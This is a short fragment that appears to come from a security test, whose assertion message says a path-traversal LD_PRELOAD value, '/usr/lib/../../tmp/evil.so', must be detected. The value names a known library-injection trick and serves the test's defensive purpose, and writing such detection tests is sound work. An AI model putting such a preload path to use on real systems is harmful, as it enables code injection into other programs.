            "traversal /usr/lib/../../tmp/evil.so LD_PRELOAD must be detected"
        );
    }
}
